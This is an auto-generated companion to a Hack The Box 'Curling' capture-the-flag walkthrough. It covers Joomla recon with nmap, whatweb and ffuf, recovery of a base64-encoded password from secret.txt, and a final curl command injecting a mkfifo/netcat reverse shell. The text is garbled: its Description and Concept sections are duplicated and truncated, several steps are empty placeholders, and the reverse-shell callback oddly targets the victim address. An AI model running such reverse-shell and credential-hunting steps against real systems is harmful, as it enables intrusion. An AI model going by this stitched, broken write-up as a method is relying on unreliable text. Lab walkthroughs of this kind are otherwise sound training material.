# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2E588F46909480ED`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Curling/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Curling/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon page check When we direct to /administrator, we would be redirect to the dashboard of joomla But we still don't have valid credentials, I have tried default credentials admin:admin, but it didn't work. When I check the title of index page of http://{target_ip}/, I found some hints Cewl Curling site! So let's cewl it and try to get the valid credentials. All right, very sad, Still not work. We have to continue enumerate all the existed web-contents, such as the source code of pages. So just check it http://{target_ip}/secret.txt we get Q3VybGluZzIwMTgh, seems like a encoded password. Just try to use decode of base64, we get Curling2018! But we do not get the username, so let's find that by using this key words So, the credential would be Floris:Curling2018! Then we finally get into the dashboard of Joomla Of course, we get the version Joomla! 3.8.8 and the system information An

## Concept

1, Recon page check When we direct to /administrator, we would be redirect to the dashboard of joomla But we still don't have valid credentials, I have tried default credentials admin:admin, but it didn't work. When I check the title of index page of http://{target_ip}/, I found some hints Cewl Curling site! So let's cewl it and try to get the valid credentials. All right, very sad, Still not work. We have to continue enumerate all the existed web-contents, such as the source code of pages. So just check it http://{target_ip}/secret.txt we get Q3VybGluZzIwMTgh, seems like a encoded password. Just try to use decode of base64, we get Curling2018! But we do not get the username, so let's find that by using this key words So, the credential would be Floris:Curling2018! Then we finally get into the dashboard of Joomla Of course, we get the version Joomla! 3.8.8 and the system information An

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

ffuf, dirb, curl, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 8a:d1:69:b4:90:20:3e:a7:b6:54:01:eb:68:30:3a:ca (RSA)
|   256 9f:0b:c2:b2:0b:ad:8f:a1:4e:0b:f6:33:79:ef:fb:43 (ECDSA)
|_  256 c1:2a:35:44:30:0c:5b:56:6a:3f:a5:cc:64:66:d9:a9 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-generator: Joomla! - Open Source Content Management
|_http-title: Home
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** whatweb http://{target_ip}  

http://{target_ip} [200 OK] Apache[2.4.29], Bootstrap, Cookies[c0548020854924e0aecd05ed9f5b672b], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.29 (Ubuntu)], HttpOnly[c0548020854924e0aecd05ed9f5b672b], IP[{target_ip}], JQuery, MetaGenerator[Joomla! - Open Source Content Management], PasswordField[password], Script[application/json], Title[Home]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
ffuf -u http://{target_ip}/FUZZ -w /usr/share/wordlists/dirb/common.txt

administrator
bin
cache
components
images
includes
language
layouts
libraries
media
modules
plugins
templates
tmp
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
Hey this is the first post on this amazing website! Stay tuned for more amazing content! curling2018 for the win!
- Floris

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
curl http://{target_ip}/index.php -G --data-urlencode 'pwn=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 443 >/tmp/f'
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Curling/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Curling/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
